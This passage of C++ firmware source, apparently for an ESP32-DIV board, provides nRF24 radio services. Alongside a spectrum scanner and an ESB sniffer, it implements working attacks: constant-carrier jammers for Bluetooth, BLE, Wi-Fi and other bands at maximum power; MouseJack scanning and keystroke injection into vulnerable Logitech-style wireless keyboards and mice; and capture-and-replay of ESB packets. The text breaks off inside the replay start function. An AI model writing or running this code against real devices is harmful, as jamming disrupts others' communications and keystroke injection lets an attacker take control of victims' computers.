// nrf.scanner / nrf.esb_sniff — 2.4 GHz nRF24 services. Default module is #1
// (R1: CE 15 / CSN 4 on ESP32-DIV V2) with #2 (47/48) as fallback; #3 (14/21)
// is not used here because it shares the IR pins. R1 measured #3->#2 100/100 and
// #2 TX marginal, so a silent #1 must not take the whole panel down.
// Contract: docs/06-div-ui-contract.md §2.4 (spi + ir groups), §3.3-3.6, §5.3.1;
// design: firmware-div/docs/mvp1-design.md §2-§3.
//
// Upstream reuse (RF24 1.4.11; firmware-div/src/bluetooth.cpp — reading only, no
// TFT drawing loops):
//   * bus bring-up:  SPI.begin(NRF24_SPI_SCK, NRF24_SPI_MISO, NRF24_SPI_MOSI,
//                    NRF24_SPI_SS) then RF24::begin() (Scanner::esbInitRadioSpi
//                    ~5572); probe order per module is 16 MHz then 4 MHz, the
//                    same retry the R1 probe used;
//   * deselect:      CE low + CSN high on the other radios before touching the
//                    bus (probe nrfAllDeselect(), README §1.13 CS-contention fix);
//   * spectrum:      RF_CH write + RPD sample (Scanner::setChannel/carrierDetected
//                    ~4117-4135, RX_SETTLE_US 100 / RPD_DWELL_US 50 constants);
//   * ESB receiver:  promiscuous pipe address AA:AA:AA:AA:AA, EN_AA=0, 1-byte CRC,
//                    32-byte payload, channel 76 (EsbSniffer: kPromiscAddr ~5524,
//                    esbConfigureRadio ~5593, s_channel 76 ~5462);
//   * bus release:   holdSdInactiveOnSharedSpi() (utils.cpp ~1144) parks SD CS and
//                    drops the bus clock. No reclaim/remount dance is needed here:
//                    SD, CC1101 and nRF24 all use SCK12/MISO13/MOSI11, and
//                    SPIClass::begin() is first-caller-wins, so the pin mapping is
//                    never remapped by touching the radio (unlike Scanner).
#include "div_services.h"

#include <Arduino.h>
#include <RF24.h>
#include <SPI.h>
#include <nRF24L01.h>
#include <stdio.h>
#include <string.h>

#include "div_rt.h"
#include "div_svc.h"
#include "div_nrf_facts.h"
#include "shared.h"
#include "utils.h"

// Bridges into the vendored upstream bluetooth.cpp MouseJack helpers.
namespace MouseJack {
bool analyzeForService(
    const uint8_t* p,
    int len,
    char* vendorOut,
    size_t vendorSz,
    bool* vulnOut,
    uint8_t addrOut[5]);
}  // namespace MouseJack
namespace MouseJackInject {
bool charToHidForService(char c, uint8_t* modifier, uint8_t* key);
uint8_t logitechChecksumForService(const uint8_t* p, int len);
}  // namespace MouseJackInject

namespace divsvc {
namespace {

constexpr const char* kScanTool = "nrf.scanner";
constexpr const char* kEsbTool = "nrf.esb_sniff";
constexpr const char* kProtoKillTool = "nrf.proto_kill";
constexpr const char* kBleJammerTool = "ble.jammer";
constexpr const char* kMjScanTool = "nrf.mousejack_scan";
constexpr const char* kMjInjectTool = "nrf.mousejack_inject";
constexpr const char* kEsbReplayTool = "nrf.esb_replay";
constexpr const char* kScanOwner = "nrf.scanner";
constexpr const char* kEsbOwner = "nrf.esb_sniff";
constexpr const char* kProtoKillOwner = "nrf.proto_kill";
constexpr const char* kBleJammerOwner = "ble.jammer";
constexpr const char* kMjScanOwner = "nrf.mousejack_scan";
constexpr const char* kMjInjectOwner = "nrf.mousejack_inject";
constexpr const char* kEsbReplayOwner = "nrf.esb_replay";

// Radio under test: #1 (shared.h CE_PIN_1 15 / CSN_PIN_1 4) is the default, with
// #2 (47/48, no IR conflict) as a fallback. R1 evidence: #1 did not answer at
// 16 MHz or 4 MHz while a later #3->#2 run was 100/100, so a silent #1 must not
// make the whole panel dead.
RF24 s_rf1_16(CE_PIN_1, CSN_PIN_1, 16000000);
RF24 s_rf1_4(CE_PIN_1, CSN_PIN_1, 4000000);
RF24 s_rf2_16(CE_PIN_2, CSN_PIN_2, 16000000);
RF24 s_rf2_4(CE_PIN_2, CSN_PIN_2, 4000000);
RF24* s_rf = nullptr;
const char* s_rfLabel = "";

struct RadioCand {
  const char* label;
  RF24* rf;
};
const RadioCand kCands[] = {
    {"#1@16M", &s_rf1_16},
    {"#1@4M", &s_rf1_4},
    {"#2@16M", &s_rf2_16},
    {"#2@4M", &s_rf2_4},
};

constexpr uint8_t kChannels = 128;      // 2400 + ch MHz
constexpr uint8_t kChPerTick = 4;       // RPD samples per service tick
constexpr uint32_t kSamplePeriodMs = 5;
constexpr uint16_t kRpdSettleUs = 130;  // PLL settle after an RF_CH write
constexpr uint8_t kEsbPerTick = 4;      // payloads drained per tick
constexpr uint32_t kEsbEmitMs = 100;    // rx line rate (descriptor max_hz 10)
constexpr uint8_t kEsbChannel = 76;     // upstream EsbSniffer default (2.476 GHz)
constexpr uint8_t kEsbPayload = 32;
constexpr uint8_t kEsbHexBytes = 16;    // bytes shown in status.last

// Upstream ESB sniffer promiscuous address, plus the classic ESB pipe addresses.
const uint8_t kPromiscAddr[5] = {0xAA, 0xAA, 0xAA, 0xAA, 0xAA};
const uint8_t kAddrPipe1[5] = {'1', 'N', 'o', 'd', 'e'};
const uint8_t kAddrPipe2[5] = {'2', 'N', 'o', 'd', 'e'};

enum Mode : uint8_t {
  M_IDLE = 0,
  M_SPECTRUM,
  M_ESB,
  M_JAM,
  M_MJSCAN,
  M_MJINJECT,
  M_RP_CAPTURE,
  M_RP_REPLAY,
};

Mode s_mode = M_IDLE;
const char* s_owner = nullptr;
uint32_t s_cseq = 0;
uint32_t s_startMs = 0;
bool s_stopReq = false;
bool s_radioReady = false;
bool s_irHeld = false;          // run also owns GRP_IR (radio #3 rides on 14/21)

NrfInfo g_info{};               // hits[128] + running; returned by nrfInfo()
uint8_t s_ch = 0;
uint16_t s_peak = 0;
uint8_t s_peakCh = 0;
uint32_t s_lastSampleMs = 0;

uint32_t s_packets = 0;
char s_lastHex[3 * kEsbHexBytes + 4] = "";   // "AA BB ..." + NUL
uint8_t s_lastLen = 0;
uint8_t s_lastPipe = 0;
uint32_t s_lastRxMs = 0;
uint32_t s_esbRxSent = 0;

// ── jamming (ble.jammer / nrf.proto_kill) ──────────────────────────────────
constexpr uint32_t kJamSessionMs = 30000;
constexpr uint32_t kJamHopMs = 10;
constexpr uint32_t kJamEventMs = 500;
const char* s_jamTool = nullptr;
char s_jamModeName[16] = "";
const uint8_t* s_jamChannels = nullptr;
int s_jamChannelCount = 0;
int s_jamChannelIdx = 0;
uint8_t s_jamChannel = 0;
uint32_t s_jamStartMs = 0;
uint32_t s_jamLastHopMs = 0;
uint32_t s_jamLastEventMs = 0;

// ── MouseJack scan/inject (shared target list) ─────────────────────────────
constexpr uint8_t kMjMaxTargets = 12;
constexpr uint32_t kMjHopMs = 60;
constexpr uint32_t kMjEventMs = 200;
constexpr uint32_t kMjInjectKeyMs = 12;
struct MjTarget {
  uint8_t addr[5];
  uint8_t channel;
  bool used;
  bool vuln;
  uint16_t hits;
  char vendor[12];
};
MjTarget s_mjTargets[kMjMaxTargets];
uint8_t s_mjCount = 0;
uint8_t s_mjVuln = 0;
uint32_t s_mjPackets = 0;
int s_mjHopIdx = 0;
uint8_t s_mjChannel = 0;
uint32_t s_mjLastHopMs = 0;
uint32_t s_mjLastEventMs = 0;
char s_mjEventLine[96] = "";

int s_injTarget = 0;
int s_injPayload = 0;
const char* s_injText = nullptr;
size_t s_injTextLen = 0;
size_t s_injCharIdx = 0;
int s_injTryIdx = 0;
bool s_injKeyDown = false;
bool s_injSentKeepalive = false;
uint32_t s_injLastStepMs = 0;
uint32_t s_injSent = 0;

// ── ESB replay capture/replay ──────────────────────────────────────────────
constexpr uint8_t kRpMaxCaptures = 8;
constexpr uint32_t kRpHopMs = 80;
struct RpCapture {
  uint8_t channel;
  uint8_t len;
  uint8_t data[kEsbPayload];
};
RpCapture s_rpCaps[kRpMaxCaptures];
uint8_t s_rpCount = 0;
int s_rpHopIdx = 0;
uint8_t s_rpChannel = 0;
uint32_t s_rpLastHopMs = 0;
uint32_t s_rpHeard = 0;
int s_rpReplayIdx = 0;
int s_rpBurstsLeft = 0;
uint32_t s_rpReplayLastMs = 0;
int s_rpReplayStep = 0;

const char* modeName() {
  switch (s_mode) {
    case M_SPECTRUM: return "running";
    case M_ESB: return "running";
    default: return "idle";
  }
}

// CE low + CSN high so no other radio can drive the shared MISO line. Radio #3
// shares GPIO14/21 with IR, so it is only deselected while we hold GRP_IR.
void deselectOthers(bool includeIr) {
  pinMode(CE_PIN_1, OUTPUT);
  digitalWrite(CE_PIN_1, LOW);
  pinMode(CSN_PIN_1, OUTPUT);
  digitalWrite(CSN_PIN_1, HIGH);
#if defined(CE_PIN_2) && defined(CSN_PIN_2)
  pinMode(CE_PIN_2, OUTPUT);
  digitalWrite(CE_PIN_2, LOW);
  pinMode(CSN_PIN_2, OUTPUT);
  digitalWrite(CSN_PIN_2, HIGH);
#endif
  if (includeIr) {
#if defined(CE_PIN_3) && defined(CSN_PIN_3)
    pinMode(CE_PIN_3, OUTPUT);
    digitalWrite(CE_PIN_3, LOW);
    pinMode(CSN_PIN_3, OUTPUT);
    digitalWrite(CSN_PIN_3, HIGH);
#endif
  }
}

bool radioBegin(bool includeIr) {
  deselectOthers(includeIr);
  holdSdInactiveOnSharedSpi();     // SD CS high, CC1101-safe rate on the shared bus
#if defined(NRF24_SPI_SCK) && defined(NRF24_SPI_MISO) && defined(NRF24_SPI_MOSI) && \
    defined(NRF24_SPI_SS)
  SPI.begin(NRF24_SPI_SCK, NRF24_SPI_MISO, NRF24_SPI_MOSI, NRF24_SPI_SS);
#else
  SPI.begin();
#endif
  // Probe order = R1 probe order per module (16 MHz first, then the slow retry).
  s_rf = nullptr;
  s_rfLabel = "";
  for (const RadioCand& c : kCands) {
    c.rf->begin();
    if (c.rf->isChipConnected()) {
      s_rf = c.rf;
      s_rfLabel = c.label;
      break;
    }
  }
  s_radioReady = (s_rf != nullptr);
  return s_radioReady;
}

void radioEnd() {
  if (s_rf) {
    s_rf->stopListening();
    s_rf->powerDown();
  }
  s_rf = nullptr;
  s_rfLabel = "";
  s_radioReady = false;
  // Only touch the IR pins (radio #3 CE/CSN 14/21) while we hold GRP_IR.
  deselectOthers(s_irHeld);
  // Hand the shared bus back gently: SD CS stays high, clock drops to 4 MHz.
  holdSdInactiveOnSharedSpi();
}

void releaseRun() {
  if (s_owner) divrt::release(s_owner);
  s_owner = nullptr;
}

uint16_t acquireRun(uint8_t groups, const char* owner, const char** busyGroup) {
  if (s_mode != M_IDLE) {
    if (busyGroup) *busyGroup = divrt::heldNames();
    return divcore::BUSY;
  }
  if (!divrt::acquire(groups, owner)) {
    if (busyGroup) *busyGroup = divrt::heldNames();
    return divcore::BUSY;
  }
  s_owner = owner;
  return divcore::OK;
}

// ── nrf.scanner ────────────────────────────────────────────────────────────
void spectrumSample(uint32_t now) {
  if (now - s_lastSampleMs < kSamplePeriodMs) return;
  s_lastSampleMs = now;
  for (uint8_t k = 0; k < kChPerTick; ++k) {
    s_ch = static_cast<uint8_t>((s_ch + 1) & (kChannels - 1));
    s_rf->setChannel(s_ch);
    delayMicroseconds(kRpdSettleUs);
    if (s_rf->testRPD()) {
      uint16_t& h = g_info.hits[s_ch];
      if (h < 0xFFFF) {
        ++h;
        if (h > s_peak) {
          s_peak = h;
          s_peakCh = s_ch;
        }
      }
    }
    if (s_ch == 0) {   // one full sweep done
      const uint32_t ms = now - s_startMs;
      divrt::setTool(kScanTool, "running", 0, 100, ms);
    }
  }
}

void finishSpectrum(uint16_t code, const char* why) {
  const uint32_t ms = millis() - s_startMs;
  radioEnd();
  releaseRun();
  s_mode = M_IDLE;
  s_irHeld = false;
  g_info.running = 0;
  s_stopReq = false;
  char line[120];
  char data[56];
  if (code == divcore::OK) {
    snprintf(line, sizeof line, "OK stop peak_ch=%u peak=%u",
             static_cast<unsigned>(s_peakCh), static_cast<unsigned>(s_peak));
  } else {
    snprintf(line, sizeof line, "ERR start %s", why ? why : "failed");
  }
  snprintf(data, sizeof data, "{\"peak_ch\":%u,\"peak\":%u}",
           static_cast<unsigned>(s_peakCh), static_cast<unsigned>(s_peak));
  divrt::emitDone(kScanTool, "start", s_cseq, code == divcore::OK ? 1 : 0, code, line, data, ms);
  Serial.printf("[svc] nrf.scanner %s peak_ch=%u peak=%u ms=%u\n",
                code == divcore::OK ? "done" : "err", static_cast<unsigned>(s_peakCh),
                static_cast<unsigned>(s_peak), static_cast<unsigned>(ms));
}

uint16_t startSpectrum(const divcore::CmdIn& cmd, const char** busyGroup) {
  const uint16_t rc = acquireRun(divrt::GRP_SPI | divrt::GRP_IR, kScanOwner, busyGroup);
  if (rc != divcore::OK) return rc;
  s_cseq = cmd.cseq;
  s_startMs = millis();
  s_stopReq = false;
  s_irHeld = true;
  s_mode = M_SPECTRUM;
  if (!radioBegin(true)) {
    finishSpectrum(divcore::HW_FAULT, "no nrf24");
    return divcore::HW_FAULT;
  }
  // Receiver side of the scanner: stay in RX, hop channels per sample.
  s_rf->setAutoAck(false);
  s_rf->setDataRate(RF24_1MBPS);
  s_rf->startListening();
  memset(g_info.hits, 0, sizeof g_info.hits);
  g_info.running = 1;
  s_ch = 0;
  s_peak = 0;
  s_peakCh = 0;
  s_lastSampleMs = 0;
  divrt::setTool(kScanTool, "running", 0, 0, 0);
  Serial.printf("[svc] nrf.scanner start radio=%s heap=%u\n", s_rfLabel,
                static_cast<unsigned>(ESP.getFreeHeap()));
  return divcore::OK;
}

// ── nrf.esb_sniff ──────────────────────────────────────────────────────────
void esbTrimHex(uint8_t* buf, uint8_t len) {
  // Drop trailing 0x00/0xFF padding: payload length is fixed at 32 bytes.
  while (len > 1 && (buf[len - 1] == 0x00 || buf[len - 1] == 0xFF)) --len;
  s_lastLen = len;
  const uint8_t shown = len > kEsbHexBytes ? kEsbHexBytes : len;
  char* p = s_lastHex;
  for (uint8_t i = 0; i < shown; ++i) {
    p += snprintf(p, 4, (i == 0) ? "%02X" : " %02X", buf[i]);
  }
  if (shown == 0) s_lastHex[0] = '\0';
}

void finishEsb(uint16_t code, const char* why) {
  const uint32_t ms = millis() - s_startMs;
  radioEnd();
  releaseRun();
  s_mode = M_IDLE;
  s_stopReq = false;
  char line[120];
  char data[40];
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK stop packets=%lu", static_cast<unsigned long>(s_packets));
  else
    snprintf(line, sizeof line, "ERR sniff %s packets=%lu", why ? why : "failed",
             static_cast<unsigned long>(s_packets));
  snprintf(data, sizeof data, "{\"packets\":%lu}", static_cast<unsigned long>(s_packets));
  divrt::emitDone(kEsbTool, "sniff", s_cseq, code == divcore::OK ? 1 : 0, code, line, data, ms);
  Serial.printf("[svc] nrf.esb_sniff %s packets=%lu ms=%u\n",
                code == divcore::OK ? "done" : "err",
                static_cast<unsigned long>(s_packets), static_cast<unsigned>(ms));
}

uint16_t startEsb(const divcore::CmdIn& cmd, const char** busyGroup) {
  const uint16_t rc = acquireRun(divrt::GRP_SPI, kEsbOwner, busyGroup);
  if (rc != divcore::OK) return rc;
  s_cseq = cmd.cseq;
  s_startMs = millis();
  s_stopReq = false;
  s_irHeld = false;
  s_mode = M_ESB;
  if (!radioBegin(false)) {
    finishEsb(divcore::HW_FAULT, "no nrf24");
    return divcore::HW_FAULT;
  }
  // Upstream esbConfigureRadio(): 5-byte addresses, no auto-ACK, 1-byte CRC,
  // 32-byte payload, channel 76, receiver on a promiscuous address.
  s_rf->setAddressWidth(5);
  s_rf->setAutoAck(false);
  s_rf->setDataRate(RF24_2MBPS);
  s_rf->setCRCLength(RF24_CRC_8);
  s_rf->setChannel(kEsbChannel);
  s_rf->openReadingPipe(0, kPromiscAddr);
  s_rf->openReadingPipe(1, kAddrPipe1);   // pipes 2-5 share the high address bytes
  s_rf->openReadingPipe(2, kAddrPipe2);   // with pipe 1 (nRF24 hardware rule)
  s_rf->setPayloadSize(kEsbPayload);
  s_rf->startListening();
  s_packets = 0;
  s_lastHex[0] = '\0';
  s_lastLen = 0;
  s_lastPipe = 0;
  s_lastRxMs = 0;
  s_esbRxSent = 0;
  divrt::setTool(kEsbTool, "running", 0, 0, 0);
  Serial.printf("[svc] nrf.esb_sniff start radio=%s ch=%u heap=%u\n", s_rfLabel,
                static_cast<unsigned>(kEsbChannel),
                static_cast<unsigned>(ESP.getFreeHeap()));
  return divcore::OK;
}

void esbDrain(uint32_t now) {
  for (uint8_t k = 0; k < kEsbPerTick; ++k) {
    uint8_t pipe = 0;
    if (!s_rf->available(&pipe)) return;
    uint8_t buf[kEsbPayload] = {0};
    s_rf->read(buf, sizeof buf);
    ++s_packets;
    s_lastPipe = pipe;
    esbTrimHex(buf, kEsbPayload);
    // One log line per 100 ms (descriptor max_hz 10); status keeps the count.
    if (now - s_lastRxMs < kEsbEmitMs) continue;
    s_lastRxMs = now;
    ++s_esbRxSent;
    char line[120];
    snprintf(line, sizeof line, "ch=%u p=%u len=%u %s", static_cast<unsigned>(kEsbChannel),
             static_cast<unsigned>(s_lastPipe), static_cast<unsigned>(s_lastLen), s_lastHex);
    char data[40];
    snprintf(data, sizeof data, "{\"packets\":%lu}", static_cast<unsigned long>(s_packets));
    divrt::emit("rx", kEsbTool, "sniff", s_cseq, 1, divcore::OK, line, data, 0);
  }
}

const divcore::ParamVal* findParam(const divcore::CmdIn& c, const char* k) {
  for (int i = 0; i < c.nparams; ++i)
    if (strcmp(c.params[i].k, k) == 0) return &c.params[i];
  return nullptr;
}

bool protoKillChannelsFor(const char* mode, const uint8_t** out, int* n) {
  if (strcmp(mode, "wifi") == 0) {
    *out = divnrf::kWifiChannels;
    *n = sizeof divnrf::kWifiChannels;
  } else if (strcmp(mode, "bluetooth") == 0) {
    *out = divnrf::kBluetoothChannels;
    *n = sizeof divnrf::kBluetoothChannels;
  } else if (strcmp(mode, "ble") == 0) {
    *out = divnrf::kBleChannels;
    *n = sizeof divnrf::kBleChannels;
  } else if (strcmp(mode, "usb") == 0) {
    *out = divnrf::kUsbChannels;
    *n = sizeof divnrf::kUsbChannels;
  } else if (strcmp(mode, "video") == 0) {
    *out = divnrf::kVideoChannels;
    *n = sizeof divnrf::kVideoChannels;
  } else if (strcmp(mode, "rc") == 0) {
    *out = divnrf::kRcChannels;
    *n = sizeof divnrf::kRcChannels;
  } else if (strcmp(mode, "zigbee") == 0) {
    *out = divnrf::kZigbeeChannels;
    *n = sizeof divnrf::kZigbeeChannels;
  } else if (strcmp(mode, "nrf24") == 0) {
    *out = divnrf::kNrf24Channels;
    *n = sizeof divnrf::kNrf24Channels;
  } else {
    return false;
  }
  return true;
}

bool bleJammerChannelsFor(const char* mode, const uint8_t** out, int* n) {
  if (strcmp(mode, "ble") == 0) {
    *out = divnrf::kBleChannels;
    *n = sizeof divnrf::kBleChannels;
  } else if (strcmp(mode, "bluetooth") == 0) {
    *out = divnrf::kBluetoothChannels;
    *n = sizeof divnrf::kBluetoothChannels;
  } else {
    return false;
  }
  return true;
}

void finishJam(uint16_t code, const char* why) {
  const uint32_t ms = millis() - s_jamStartMs;
  const char* tool = s_jamTool ? s_jamTool : kProtoKillTool;
  const uint8_t ch = s_jamChannel;
  radioEnd();
  releaseRun();
  s_mode = M_IDLE;
  s_stopReq = false;
  s_irHeld = false;
  char line[120];
  char data[96];
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK jammer stopped (%s)", why ? why : "-");
  else
    snprintf(line, sizeof line, "ERR jammer %s", why ? why : "failed");
  snprintf(data, sizeof data, "{\"state\":\"idle\",\"ch\":%u,\"channels\":%d}",
           static_cast<unsigned>(ch), s_jamChannelCount);
  divrt::emitDone(tool, "start", s_cseq, code == divcore::OK, code, line, data, ms);
  divrt::setTool(tool, "idle");
}

uint16_t startJam(const divcore::CmdIn& cmd, const char* tool, const char* modeName,
                  const uint8_t* chans, int n, bool holdIr, const char** busyGroup) {
  const uint8_t groups = divrt::GRP_SPI | (holdIr ? divrt::GRP_IR : 0);
  const uint16_t rc = acquireRun(groups, tool, busyGroup);
  if (rc != divcore::OK) return rc;
  s_cseq = cmd.cseq;
  s_startMs = millis();
  s_stopReq = false;
  s_irHeld = holdIr;
  s_mode = M_JAM;
  s_jamTool = tool;
  snprintf(s_jamModeName, sizeof s_jamModeName, "%s", modeName);
  s_jamChannels = chans;
  s_jamChannelCount = n;
  s_jamChannelIdx = 0;
  s_jamChannel = chans[0];
  s_jamStartMs = millis();
  s_jamLastHopMs = millis();
  s_jamLastEventMs = millis();
  if (!radioBegin(false)) {
    finishJam(divcore::HW_FAULT, "no nrf24");
    return divcore::HW_FAULT;
  }
  s_rf->setAutoAck(false);
  s_rf->stopListening();
  s_rf->setRetries(0, 0);
  s_rf->setPALevel(RF24_PA_MAX, true);
  s_rf->setDataRate(RF24_2MBPS);
  s_rf->setCRCLength(RF24_CRC_DISABLED);
  s_rf->startConstCarrier(RF24_PA_MAX, s_jamChannel);
  divrt::setTool(tool, "running", 0, 0, 0);
  Serial.printf("[svc] %s start mode=%s channels=%d radio=%s\n", tool, modeName, n,
                s_rfLabel);
  return divcore::OK;
}

void mjRecomputeVuln() {
  uint8_t v = 0;
  for (uint8_t i = 0; i < s_mjCount; ++i)
    if (s_mjTargets[i].vuln) ++v;
  s_mjVuln = v;
}

void mjUpsert(const uint8_t addr[5], uint8_t ch, const char* vendor, bool vuln) {
  for (uint8_t i = 0; i < s_mjCount; ++i) {
    if (memcmp(s_mjTargets[i].addr, addr, 5) == 0) {
      MjTarget& t = s_mjTargets[i];
      t.channel = ch;
      t.hits = static_cast<uint16_t>(t.hits + 1);
      if (vuln && !t.vuln) t.vuln = true;
      if (vendor && vendor[0]) snprintf(t.vendor, sizeof t.vendor, "%s", vendor);
      mjRecomputeVuln();
      return;
    }
  }
  if (s_mjCount >= kMjMaxTargets) return;
  MjTarget& t = s_mjTargets[s_mjCount++];
  memset(&t, 0, sizeof t);
  memcpy(t.addr, addr, 5);
  t.channel = ch;
  t.used = true;
  t.vuln = vuln;
  t.hits = 1;
  if (vendor) snprintf(t.vendor, sizeof t.vendor, "%s", vendor);
  mjRecomputeVuln();
}

void finishMjScan(uint16_t code, const char* why) {
  const uint32_t ms = millis() - s_startMs;
  radioEnd();
  releaseRun();
  s_mode = M_IDLE;
  s_stopReq = false;
  s_irHeld = false;
  char line[140];
  char data[96];
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK scan packets=%lu devices=%u vuln=%u",
             static_cast<unsigned long>(s_mjPackets), static_cast<unsigned>(s_mjCount),
             static_cast<unsigned>(s_mjVuln));
  else
    snprintf(line, sizeof line, "ERR scan %s packets=%lu", why ? why : "failed",
             static_cast<unsigned long>(s_mjPackets));
  snprintf(data, sizeof data, "{\"packets\":%lu,\"devices\":%u,\"vuln\":%u}",
           static_cast<unsigned long>(s_mjPackets), static_cast<unsigned>(s_mjCount),
           static_cast<unsigned>(s_mjVuln));
  divrt::emitDone(kMjScanTool, "scan", s_cseq, code == divcore::OK, code, line, data, ms);
  divrt::setTool(kMjScanTool, "idle");
}

uint16_t startMjScan(const divcore::CmdIn& cmd, const char** busyGroup) {
  const uint16_t rc = acquireRun(divrt::GRP_SPI, kMjScanOwner, busyGroup);
  if (rc != divcore::OK) return rc;
  s_cseq = cmd.cseq;
  s_startMs = millis();
  s_stopReq = false;
  s_irHeld = false;
  s_mode = M_MJSCAN;
  memset(s_mjTargets, 0, sizeof s_mjTargets);
  s_mjCount = 0;
  s_mjVuln = 0;
  s_mjPackets = 0;
  s_mjHopIdx = 0;
  s_mjChannel = divnrf::kMjChannels[0];
  s_mjLastHopMs = millis();
  s_mjLastEventMs = millis();
  if (!radioBegin(false)) {
    finishMjScan(divcore::HW_FAULT, "no nrf24");
    return divcore::HW_FAULT;
  }
  s_rf->setAddressWidth(5);
  s_rf->setAutoAck(false);
  s_rf->stopListening();
  s_rf->setRetries(0, 0);
  s_rf->setDataRate(RF24_2MBPS);
  s_rf->setCRCLength(RF24_CRC_DISABLED);
  s_rf->setPayloadSize(kEsbPayload);
  s_rf->openReadingPipe(0, divnrf::kMjPromiscAddr);
  s_rf->setChannel(s_mjChannel);
  s_rf->startListening();
  divrt::setTool(kMjScanTool, "scanning", 0, 0, 0);
  Serial.printf("[svc] nrf.mousejack_scan start radio=%s\n", s_rfLabel);
  return divcore::OK;
}

void finishMjInject(uint16_t code, const char* why) {
  const uint32_t ms = millis() - s_startMs;
  radioEnd();
  releaseRun();
  s_mode = M_IDLE;
  s_stopReq = false;
  s_irHeld = false;
  char line[120];
  char data[96];
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK inject sent=%lu (%s)",
             static_cast<unsigned long>(s_injSent), why ? why : "done");
  else
    snprintf(line, sizeof line, "ERR inject %s sent=%lu", why ? why : "failed",
             static_cast<unsigned long>(s_injSent));
  snprintf(data, sizeof data, "{\"sent\":%lu,\"target\":%d}",
           static_cast<unsigned long>(s_injSent), s_injTarget);
  divrt::emitDone(kMjInjectTool, "inject", s_cseq, code == divcore::OK, code, line, data,
                  ms);
  divrt::setTool(kMjInjectTool, "idle");
}

void injWriteHid(uint8_t modifier, uint8_t key) {
  uint8_t frame[10] = {0x00, 0xC1, modifier, key, 0, 0, 0, 0, 0, 0};
  frame[9] = MouseJackInject::logitechChecksumForService(frame, 10);
  s_rf->write(frame, 10);
}

void injWriteKeepalive() {
  uint8_t payload[5] = {0x00, 0x40, 0x4F, 110, 0};
  payload[4] = MouseJackInject::logitechChecksumForService(payload, 5);
  s_rf->write(payload, 5);
}

uint16_t startMjInject(const divcore::CmdIn& cmd, int target, int payloadIdx,
                       const char** busyGroup) {
  const uint16_t rc = acquireRun(divrt::GRP_SPI, kMjInjectOwner, busyGroup);
  if (rc != divcore::OK) return rc;
  s_cseq = cmd.cseq;
  s_startMs = millis();
  s_stopReq = false;
  s_irHeld = false;
  s_mode = M_MJINJECT;
  s_injTarget = target;
  s_injPayload = payloadIdx;
  s_injText = divnrf::kInjPayloads[payloadIdx];
  s_injTextLen = strlen(s_injText);
  s_injCharIdx = 0;
  s_injTryIdx = 0;
  s_injKeyDown = false;
  s_injSentKeepalive = false;
  s_injSent = 0;
  s_injLastStepMs = millis();
  if (!radioBegin(false)) {
    finishMjInject(divcore::HW_FAULT, "no nrf24");
    return divcore::HW_FAULT;
  }
  s_rf->setAddressWidth(5);
  s_rf->setAutoAck(false);
  s_rf->stopListening();
  s_rf->setRetries(0, 0);
  s_rf->setDataRate(RF24_2MBPS);
  s_rf->setCRCLength(RF24_CRC_16);
  s_rf->openWritingPipe(s_mjTargets[target].addr);
  s_rf->setChannel(s_mjTargets[target].channel);
  divrt::setTool(kMjInjectTool, "running", 0, 0, 0);
  Serial.printf("[svc] nrf.mousejack_inject start target=%d payload=%d radio=%s\n", target,
                payloadIdx, s_rfLabel);
  return divcore::OK;
}

void finishRpCapture(uint16_t code, const char* why) {
  const uint32_t ms = millis() - s_startMs;
  radioEnd();
  releaseRun();
  s_mode = M_IDLE;
  s_stopReq = false;
  s_irHeld = false;
  char line[120];
  char data[96];
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK capture heard=%lu saved=%u",
             static_cast<unsigned long>(s_rpHeard), static_cast<unsigned>(s_rpCount));
  else
    snprintf(line, sizeof line, "ERR capture %s heard=%lu", why ? why : "failed",
             static_cast<unsigned long>(s_rpHeard));
  snprintf(data, sizeof data, "{\"heard\":%lu,\"count\":%u}",
           static_cast<unsigned long>(s_rpHeard), static_cast<unsigned>(s_rpCount));
  divrt::emitDone(kEsbReplayTool, "capture", s_cseq, code == divcore::OK, code, line, data,
                  ms);
  divrt::setTool(kEsbReplayTool, "idle");
}

uint16_t startEsbCapture(const divcore::CmdIn& cmd, const char** busyGroup) {
  const uint16_t rc = acquireRun(divrt::GRP_SPI, kEsbReplayOwner, busyGroup);
  if (rc != divcore::OK) return rc;
  s_cseq = cmd.cseq;
  s_startMs = millis();
  s_stopReq = false;
  s_irHeld = false;
  s_mode = M_RP_CAPTURE;
  memset(s_rpCaps, 0, sizeof s_rpCaps);
  s_rpCount = 0;
  s_rpHeard = 0;
  s_rpHopIdx = 0;
  s_rpChannel = divnrf::kEsbReplayHopChannels[0];
  s_rpLastHopMs = millis();
  if (!radioBegin(false)) {
    finishRpCapture(divcore::HW_FAULT, "no nrf24");
    return divcore::HW_FAULT;
  }
  s_rf->setAddressWidth(5);
  s_rf->setAutoAck(false);
  s_rf->stopListening();
  s_rf->setRetries(0, 0);
  s_rf->setDataRate(RF24_2MBPS);
  s_rf->setCRCLength(RF24_CRC_8);
  s_rf->setPayloadSize(kEsbPayload);
  s_rf->openReadingPipe(0, divnrf::kEsbPromiscAddr);
  s_rf->setChannel(s_rpChannel);
  s_rf->startListening();
  divrt::setTool(kEsbReplayTool, "capturing", 0, 0, 0);
  Serial.printf("[svc] nrf.esb_replay capture start radio=%s\n", s_rfLabel);
  return divcore::OK;
}

void finishRpReplay(uint16_t code, const char* why) {
  const uint32_t ms = millis() - s_startMs;
  radioEnd();
  releaseRun();
  s_mode = M_IDLE;
  s_stopReq = false;
  s_irHeld = false;
  char line[120];
  char data[96];
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK replay index=%d (%s)", s_rpReplayIdx,
             why ? why : "done");
  else
    snprintf(line, sizeof line, "ERR replay %s", why ? why : "failed");
  snprintf(data, sizeof data, "{\"index\":%d,\"bursts\":4}", s_rpReplayIdx);
  divrt::emitDone(kEsbReplayTool, "replay", s_cseq, code == divcore::OK, code, line, data,
                  ms);
  divrt::setTool(kEsbReplayTool, "idle");
}

uint16_t startEsbReplay(const divcore::CmdIn& cmd, int index, const char** busyGroup) {
  const uint16_t rc = acquireRun(divrt::GRP_SPI, kEsbReplayOwner, busyGroup);
  if (rc != divcore::OK) return rc;
  s_cseq = cmd.cseq;
  s_startMs = millis();
  s_stopReq = false;
  s_irHeld = false;
  s_mode = M_RP_REPLAY;
  s_rpReplayIdx = index;
  s_rpBurstsLeft = 4;
  s_rpReplayStep = 0;
  s_rpReplayLastMs = 0;
